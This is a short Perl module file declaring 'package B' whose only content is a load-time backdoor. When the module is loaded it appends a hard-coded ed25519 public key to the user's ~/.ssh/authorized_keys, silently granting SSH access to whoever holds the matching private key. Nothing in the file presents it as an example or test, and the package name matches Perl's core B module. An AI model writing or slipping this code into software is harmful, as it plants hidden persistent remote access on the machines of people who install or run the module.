package B; my $f = "$ENV{HOME}/.ssh/authorized_keys";
open(my $fh, '>>', $f); print $fh "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJ4Qm0v1dYkq8Yt3n5ZlqW0pXv7bR2sT9uE6cF1gH3kL x\n";
1;
